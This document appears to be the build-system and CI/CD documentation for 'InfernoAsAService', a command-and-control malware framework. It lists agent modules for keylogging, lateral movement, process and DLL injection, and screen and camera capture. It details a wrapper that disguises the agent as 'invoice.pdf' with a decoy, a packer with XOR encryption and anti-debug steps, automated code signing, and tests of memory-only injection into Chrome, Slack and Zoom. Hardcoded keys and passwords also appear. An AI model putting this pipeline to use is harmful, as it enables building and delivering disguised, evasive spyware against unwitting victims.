# Build System & CI/CD Pipeline

## 1. Build System Overview

The project uses **CMake** (minimum version 3.15) with **C++17** as the language standard. All targets are defined in a single root `CMakeLists.txt` (446 lines), with the wrapper target in `wrapper/CMakeLists.txt` (272 lines). There are no per-directory CMakeLists for `client/`, `server/`, or `common/`.

### 1.1 Project Configuration

```cmake
cmake_minimum_required(VERSION 3.15)
project(InfernoAsAService VERSION 1.0.0 LANGUAGES CXX)

set(CMAKE_CXX_STANDARD 17)
set(CMAKE_CXX_STANDARD_REQUIRED ON)
set(CMAKE_CXX_EXTENSIONS OFF)
```

### 1.2 Compiler Flags

| Platform | Flags |
|---|---|
| MSVC (Windows) | `/W4 /WX`, defines `NOMINMAX` |
| GCC/Clang (Linux/macOS) | `-Wall -Wextra -Wpedantic -Werror` |

### 1.3 Required Dependencies

| Dependency | Package | CMake Command |
|---|---|---|
| OpenSSL 3 | `libssl-dev` / `openssl` | `find_package(OpenSSL REQUIRED)` |
| Qt6 | Core, Widgets, Gui, Sql | `find_package(Qt6 REQUIRED COMPONENTS Core Widgets Gui Sql)` |
| nghttp2 (optional) | `libnghttp2-dev` | `find_path` + `find_library` |

Qt auto-generation features are enabled:

```cmake
set(CMAKE_AUTOMOC ON)
set(CMAKE_AUTORCC ON)
set(CMAKE_AUTOUIC ON)
```

When nghttp2 is found, the preprocessor define `INFERNO_HAVE_NGHTTP2` is added and the HTTP/2 transport source files are included.

---

## 2. Build Targets

All targets are defined in either the root `CMakeLists.txt` or `wrapper/CMakeLists.txt`.

### 2.1 Common Library — `inferno_common`

Static library providing the shared networking, cryptography, and protocol layer.

**Source files:**
- `common/src/Socket.cpp` — cross-platform TCP socket
- `common/src/Packet.cpp` — binary packet serialization/deserialization
- `common/src/CryptoContext.cpp` — AES-256-GCM encryption singleton
- `common/src/TlsTransport.cpp` — TLS transport wrapper
- `common/src/C2Transport.cpp` — C2 transport with malleable framing

**Libraries linked:** `OpenSSL::Crypto`, `OpenSSL::SSL`, optionally `nghttp2`

### 2.2 Server — `inferno_server`

The C2 server executable with Qt6 GUI, database layer, and dual TCP/HTTP2 event loop.

**Source directories included:**
- `server/src/main.cpp`
- `server/src/network/server.cpp` + `server/src/network/Http2Server.cpp` (if nghttp2)
- `server/src/ui/MainWindow.cpp`
- 12 UI component files under `server/src/ui/components/`
- `server/src/database/Inferno_Database.cpp`
- `server/src/services/Analysis.cpp` + `IntelAnalysisService.cpp`
- `server/resources/styles.qrc`

**Libraries linked:** `inferno_common`, `Qt6::Widgets`, `Qt6::Gui`, `Qt6::Core`, `Qt6::Sql`, optionally `nghttp2`, and `ws2_32` on Windows.

### 2.3 Client Agent — `inferno_client`

The cross-platform agent executable.

**Core source files:**
- `client/src/main.cpp` — entry point with daemonization
- `client/src/Agent.cpp` — agent FSM and dispatch
- `client/src/ProcessProfiler.cpp` — process enumeration
- `client/src/ShellExecutor.cpp` — shell command execution
- `client/src/KeyLogger.cpp` — keystroke capture
- `client/src/Propagator.cpp` — lateral movement
- `client/src/entry_dylib.cpp` — dylib constructor entry
- `client/src/EntitlementScanner.cpp` — TCC scanner

**Platform-specific sources:**

| Platform | Additional Sources |
|---|---|
| Windows | `WindowsInjector.cpp`, `NtApi.cpp`, `ReflectiveLoader.cpp`, `ScreenCapture.cpp`, `CameraCapture.cpp` |
| macOS/Linux | `MachInjector.cpp`, `ScreenCapture.cpp` |
| macOS only | `ScreenCapture.mm` |

**Windows-specific behavior:** `WIN32_EXECUTABLE` is intentionally NOT set; the agent uses `FreeConsole()` at runtime to hide the console window.

**Apple frameworks (macOS):** `CoreGraphics`, `Carbon`, `IOKit`, `CoreFoundation`, `AppKit`

### 2.4 Agent Dylib — `inferno_agent_dylib` (macOS)

Shared library for DYLD_INSERT_LIBRARIES injection. Output name is `inferno_agent`.

```cmake
if(APPLE)
    add_library(inferno_agent_dylib SHARED ...)
    set_target_properties(inferno_agent_dylib PROPERTIES
        OUTPUT_NAME "inferno_agent"
    )
endif()
```

### 2.5 Agent DLL — `inferno_agent_dll` (Windows)

Shared library for Windows DLL injection. Output name is `inferno_agent`.

Includes XOR-encrypted DLL embedding via `client/dll2header.py`:

```cmake
set(INFERNO_DLL_XOR_KEY "2B7E151628AED2A6")
add_custom_command(
    OUTPUT  ${DLL_EMBEDDED_HEADER}
    COMMAND ${Python3_EXECUTABLE}
            "${CMAKE_CURRENT_SOURCE_DIR}/client/dll2header.py"
            "--key" "${INFERNO_DLL_XOR_KEY}"
            "$<TARGET_FILE:inferno_agent_dll>"
            "${DLL_EMBEDDED_HEADER}"
    DEPENDS inferno_agent_dll
)
```

### 2.6 Shim — `inferno_shim` (macOS)

Minimal executable that calls `dlopen()` on the agent dylib then `pause()` indefinitely. Links `${CMAKE_DL_LIBS}`.

### 2.7 Loader — `inferno_loader` (Windows)

Windows reflective loader executable.

### 2.8 Wrapper — `inferno_wrapper` (output: `invoice.pdf`)

Defined in `wrapper/CMakeLists.txt`. Requires Python3. Embeds XOR-encrypted agent binary + shim + decoy PDF via `bin2header.py`.

**Platform-specific behavior:**

- **macOS:** Embeds `inferno_agent_dylib` + `inferno_shim`. Creates `Invoice.pdf.app` bundle with `Contents/MacOS/invoice_pdf` and `Info.plist` generated by `resources/gen_plist.py`.
- **Windows:** Embeds `inferno_client`. Includes PE packer post-processing (see Section 2.9).
- Adds `EntitlementScanner.cpp` and `MachInjector.cpp` on macOS.

### 2.9 PE Packer Integration (Windows)

The packer runs as a POST_BUILD step on `inferno_wrapper` (Windows only):

1. **NASM assembly**: `packer/stub.asm` → `packer_stub.bin` (or uses pre-compiled `packer/stub.bin`)
2. **Per-build XOR key**: Generated via `string(RANDOM LENGTH 32 ...)`
3. **Packing**: `packer/packer.py` applies LZ4 compression + XOR encryption + TLS callback injection
4. **Atomic rename**: Output written to `.packed` temp file, then renamed atomically

```cmake
string(RANDOM LENGTH 32 ALPHABET "0123456789abcdef" INFERNO_PACKER_KEY)
add_custom_command(TARGET inferno_wrapper POST_BUILD
    COMMAND ${Python3_EXECUTABLE}
            "${CMAKE_SOURCE_DIR}/packer/packer.py"
            "--input" "$<TARGET_FILE:inferno_wrapper>"
            "--output" "$<TARGET_FILE:inferno_wrapper>.packed"
            "--key" "${INFERNO_PACKER_KEY}"
            "--verbose"
    COMMAND ${CMAKE_COMMAND} -E rename
            "$<TARGET_FILE:inferno_wrapper>.packed"
            "$<TARGET_FILE:inferno_wrapper>"
)
```

Optional code signing (Phase 3.5) via `INFERNO_CODE_SIGN=ON` CMake option:

```cmake
option(INFERNO_CODE_SIGN "Sign with signtool" OFF)
```

Uses `signtool sign /fd SHA256 /a /s My /n "<subject>" /tr http://timestamp.digicert.com /td SHA256`.

### 2.10 Test Targets

| Target | Description | Dependencies |
|---|---|---|
| `inferno_tests` | Main Catch2 unit test binary | `inferno_common`, Qt6, platform libs |
| `inferno_malleable_test` | Malleable packet protocol tests | `inferno_common`, OpenSSL |
| `inferno_http2_transport_test` | HTTP/2 transport tests | `inferno_common`, nghttp2, OpenSSL |
| `inferno_socket_integration_test` | Socket integration with greeting/TCP fragmentation | `inferno_common`, OpenSSL |
| `inferno_inject_e2e_macos_test` | macOS E2E injection test | `inferno_common`, Apple frameworks |
| `inferno_macos_capture_test` | macOS screenshot capture test | Apple frameworks |

---

## 3. CMake Configuration per Platform

| OS | Recommended Generator | Toolchain | Configure Command |
|---|---|---|---|
| Linux | Ninja | GCC | `cmake -B build -S . -G Ninja` |
| macOS | Ninja | Apple Clang | `cmake -B build -S . -G Ninja` |
| Windows | Visual Studio 2019 | MSVC v142 | `cmake -B build -S . -T v142` |

### 3.1 Quick Build (all platforms)

```bash
cmake -B build -S .
cmake --build build
```

### 3.2 Build Specific Target

```bash
cmake --build build --target inferno_server
cmake --build build --target inferno_client
cmake --build build --target inferno_wrapper
cmake --build build --target inferno_tests
```

### 3.3 Windows Specifics

```powershell
# Configure with Visual Studio 2019 toolchain
cmake -B build-win -S . -T v142

# Build with packer in quick mode (skip anti-debug for CI)
cmake -B build -S . -T v142 -DINFERNO_PACKER_QUICK=ON

# Build with code signing
cmake -B build -S . -T v142 -DINFERNO_CODE_SIGN=ON -DINFERNO_CERT_SUBJECT="My Cert"

# Build Release configuration
cmake --build build --target inferno_wrapper --config Release
```

### 3.4 Running Tests

```bash
# Run all tests via CTest
ctest --test-dir build

# Run specific test
./build/inferno_tests
./build/inferno_malleable_test

# With required environment variables
INFERNO_TESTING=1 ./build/inferno_tests
```

---

## 4. Pre-Commit CI Hook

The project includes a local pre-commit CI hook that runs automatically before every commit:

```bash
=== Running Local Inferno CI ===
ninja: Entering directory `build`
ninja: no work to do.

=== Inferno TDD Suite ===
[PASS] test_socket_creation
[PASS] test_end_to_end_connection
...
[OK] Inferno built and tested successfully. Allowing commit.
```

The hook:
1. Builds all targets via Ninja (incremental — skips if up to date)
2. Runs the full `inferno_tests` TDD suite
3. If any test fails, blocks the commit with a non-zero exit code

---

## 5. CI/CD Pipeline (GitHub Actions)

The CI pipeline is defined in a single workflow: `.github/workflows/inferno_ci.yml` (216 lines).

### 5.1 Triggers

```yaml
on:
  push:
    branches: [ "main", "feat/server/Database-Wrath" ]
  pull_request:
    branches: [ "main" ]
```

### 5.2 Job Matrix

The pipeline runs 4 jobs: 3 build-test jobs (one per platform) and 1 release-sign job.

```
┌─────────────────────────────────────────────────────────────┐
│                   Inferno TDD Pipeline                       │
│                                                             │
│  git push → GitHub Actions                                   │
│       │                                                     │
│       ├── linux-build (ubuntu-latest, GCC)                  │
│       │     Ninja + PostgreSQL 16 container + inferno_tests │
│       │                                                     │
│       ├── macos-build (macos-latest, Apple Clang)           │
│       │     Ninja + PostgreSQL 16 brew + inferno_tests      │
│       │                                                     │
│       ├── windows-build (windows-latest, MSVC v142)         │
│       │     MSBuild + Qt 6.7.3 + inferno_tests              │
│       │                                                     │
│       └── release-sign (windows-latest, MSVC v142)          │
│             [release only] Qt + packer + signtool           │
│             → signed invoice.pdf.exe                        │
└─────────────────────────────────────────────────────────────┘
```

### 5.3 Linux Build (`ubuntu-latest`)

**Steps:**

1. **Checkout**: `actions/checkout@v4.1.7`
2. **Install dependencies:**
   ```bash
   sudo apt-get install -y ninja-build cmake libgl1-mesa-dev \
       qt6-base-dev libqt6sql6-psql libpq-dev
   ```
3. **PostgreSQL 16 service container:**
   ```yaml
   services:
     postgres:
       image: postgres:16
       env:
         POSTGRES_DB: inferno_db
         POSTGRES_USER: operator
         POSTGRES_PASSWORD: inferno_password_2026
       ports:
         - 5432:5432
   ```
4. **Grant schema permissions:**
   ```bash
   PGPASSWORD=inferno_password_2026 psql -h localhost -U operator \
       -d inferno_db -c "GRANT ALL ON SCHEMA public TO operator;"
   ```
5. **Configure**: `cmake -B build -S . -G Ninja`
6. **Build**: `ninja -C build`
7. **Test environment variables:**
   ```yaml
   env:
     INFERNO_TESTING: 1
     INFERNO_DB_HOST: localhost
     INFERNO_DB_PORT: 5432
     INFERNO_DB_NAME: inferno_db
     INFERNO_DB_USER: operator
     INFERNO_DB_PASSWORD: inferno_password_2026
     QT_PLUGIN_PATH: /usr/lib/x86_64-linux-gnu/qt6/plugins
   ```
8. **Run tests**: `./build/inferno_tests`

### 5.4 macOS Build (`macos-latest`)

**Steps:**

1. **Checkout**: `actions/checkout@v4.1.7`
2. **Install dependencies:**
   ```bash
   brew install ninja cmake qt postgresql@16
   brew services start postgresql@16
   sleep 10
   psql postgres -c "CREATE DATABASE inferno_db;"
   psql postgres -c "CREATE USER operator WITH PASSWORD 'inferno_password_2026';"
   psql postgres -c "GRANT ALL PRIVILEGES ON DATABASE inferno_db TO operator;"
   ```
3. **Configure**: `cmake -B build -S . -G Ninja`
4. **Build**: `ninja -C build`
5. **Run tests**: `./build/inferno_tests` with `INFERNO_TESTING=1` and `QT_PLUGIN_PATH=/opt/homebrew/lib/qt6/plugins`

### 5.5 Windows Build (`windows-latest`)

**Steps:**

1. **Checkout**: `actions/checkout@v4.1.7`
2. **Install Qt 6.7.3:**
   ```yaml
   - uses: jurplel/install-qt-action@v3.3.0
     with:
       aqtversion: '==3.1.*'
       version: '6.7.3'
       host: 'windows'
       target: 'desktop'
       arch: 'win64_msvc2019_64'
   ```
3. **Install packer dependencies:**
   ```powershell
   python -m pip install lz4
   choco install nasm -y
   ```
4. **Configure**: `cmake -B build -S . -T v142 -DINFERNO_PACKER_QUICK=ON`
5. **Build targets:**
   ```powershell
   cmake --build build --target inferno_client inferno_tests \
       inferno_loader inferno_wrapper --config Debug
   ```
6. **Run tests**: `.\build\Debug\inferno_tests.exe` with `INFERNO_TESTING=1`

### 5.6 Release Sign (Windows, on release events only)

Triggered only on `release` events. Additional steps beyond the Windows build:

1. **Decode PFX certificate from secret:**
   ```powershell
   echo "$env:PFX_B64" | base64 -d > "${{ runner.temp }}\cert.pfx"
   ```
2. **Import into certificate store:**
   ```powershell
   $pwd = ConvertTo-SecureString -String "$env:INFERNO_CERT_PASSWORD" -Force -AsPlainText
   Import-PfxCertificate -FilePath "${{ runner.temp }}\cert.pfx" \
       -CertStoreLocation Cert:\CurrentUser\My -Password $pwd | Out-Null
   ```
3. **Configure with signing enabled:**
   ```powershell
   cmake -B build -S . -T v142 -DINFERNO_PACKER_QUICK=ON `
       -DINFERNO_CODE_SIGN=ON `
       -DINFERNO_CERT_SUBJECT="Inferno Development Self-Signed"
   ```
4. **Build wrapper** (which triggers packer + signtool):
   ```powershell
   cmake --build build --target inferno_wrapper --config Release
   ```
5. **Verify signature**: `signtool verify /v /pa build\Release\invoice.pdf.exe`
6. **Verify via standalone CMake script**:
   ```powershell
   cmake -P tests/verify_code_signing.cmake
   ```
7. **Upload signed artifact**:
   ```yaml
   - uses: actions/upload-artifact@v4.6.0
     with:
       name: invoice.pdf-signed
       path: build/Release/invoice.pdf.exe
   ```

---

## 6. Code Signing Verification Script

`tests/verify_code_signing.cmake` (267 lines) is a standalone CMake script that:

1. Checks Python3 is available
2. Locates `signtool.exe` in PATH
3. Checks if the code signing certificate is already in `Cert:\CurrentUser\My`
4. If not, imports from PFX using `INFERNO_CERT_PFX` and `INFERNO_CERT_PASSWORD`
5. Generates a minimal valid PE32+ (x64) binary via inline Python (DOS header, PE signature, COFF header, PE32+ optional header, .text section with single RET instruction)
6. Signs it with `signtool`
7. Verifies the signature
8. Cleans up the temporary PE binary

This script validates the complete signing pipeline end-to-end without needing a real project build.

---

## 7. Test Certificate Generation

`scripts/gen_test_cert.sh` (85 lines) generates a self-signed code signing certificate for local development:

```bash
# Default usage — generates secrets/cert.pfx with password "inferno_dev"
./scripts/gen_test_cert.sh

# Custom password and subject
./scripts/gen_test_cert.sh mypassword "/CN=My Custom Cert"
```

The script:
1. Generates a 4096-bit RSA private key
2. Creates a self-signed X.509 certificate with Code Signing EKU (`1.3.6.1.5.5.7.3.3`)
3. Bundles into a PFX file at `secrets/cert.pfx`
4. Default password: `inferno_dev`
5. Default subject: `/CN=Inferno Development Self-Signed`

---

## 8. Wrapper Verification Script

`verify_phase4a.sh` (124 lines) is a manual verification script for the Phase 4A / Tier 2 injection pipeline:

```bash
./verify_phase4a.sh
```

It:
1. Sets `SERVER_IP=127.0.0.1`, `SERVER_PORT=4242`, `BUILD_DIR="$(pwd)/build"`
2. Kills any running instances and injectable targets (Chrome, Discord, Slack, Zoom)
3. Builds `inferno_wrapper`, `inferno_agent_dylib`, `inferno_shim`
4. Copies binaries to `/tmp`
5. Runs unit tests filtered by `injector`
6. Tests Stage 2: Shim + Dylib direct load via `DYLD_INSERT_LIBRARIES`
7. Tests Stage 3: Full wrapper injection with C2 server, checks for "Agent connected" in server log
8. Validates no `inferno_client` process is running (memory-only injection)
9. Validates dylib was deleted from disk after launch
10. Reports Tier 2 vs Tier 1 fallback mode

---

## 9. CTest Integration

```cmake
enable_testing()
add_test(NAME CoreNetworkingTests COMMAND inferno_tests)
add_test(NAME MalleablePacket COMMAND inferno_malleable_test)
add_test(NAME SocketIntegration COMMAND inferno_socket_integration_test)
set_tests_properties(SocketIntegration PROPERTIES TIMEOUT 30)
add_test(NAME Http2Transport COMMAND inferno_http2_transport_test)
add_test(NAME InjectE2EmacOS COMMAND inferno_inject_e2e_macos_test)
add_test(NAME MacOSCapture COMMAND inferno_macos_capture_test)
```

Run all registered tests:

```bash
ctest --test-dir build
```

---

## 10. Environment Variables Reference

| Variable | Set In | Purpose |
|---|---|---|
| `INFERNO_TESTING` | All CI jobs, pre-commit hook | Enables testing mode (bypasses hardware-specific code) |
| `INFERNO_DB_HOST` | Linux CI, macOS CI | PostgreSQL host (default: `localhost`) |
| `INFERNO_DB_PORT` | Linux CI, macOS CI | PostgreSQL port (default: `5432`) |
| `INFERNO_DB_NAME` | Linux CI, macOS CI | Database name (default: `inferno_db`) |
| `INFERNO_DB_USER` | Linux CI, macOS CI | Database user (default: `operator`) |
| `INFERNO_DB_PASSWORD` | Linux CI, macOS CI | Database password |
| `QT_PLUGIN_PATH` | Linux CI, macOS CI | Qt plugin path for headless test execution |
| `INFERNO_PACKER_KEY` | CMake (build-time) | Random 32-byte hex XOR key for PE packer |
| `INFERNO_PACKER_QUICK` | CMake (option) | Skip anti-debug checks in packer (CI-safe) |
| `INFERNO_CODE_SIGN` | CMake (option) | Enable code signing post-processing |
| `INFERNO_CERT_PFX` | CMake (variable) | Path to PFX certificate file |
| `INFERNO_CERT_PASSWORD` | Environment only | PFX password (never in CMake cache) |
| `INFERNO_CERT_SUBJECT` | CMake (variable) | Certificate subject CN for signtool |
| `INFERNO_CERT_PFX_B64` | GitHub secret | Base64-encoded PFX for CI |
| `INFERNO_DLL_XOR_KEY` | CMake (hardcoded) | XOR key for DLL encryption: `2B7E151628AED2A6` |
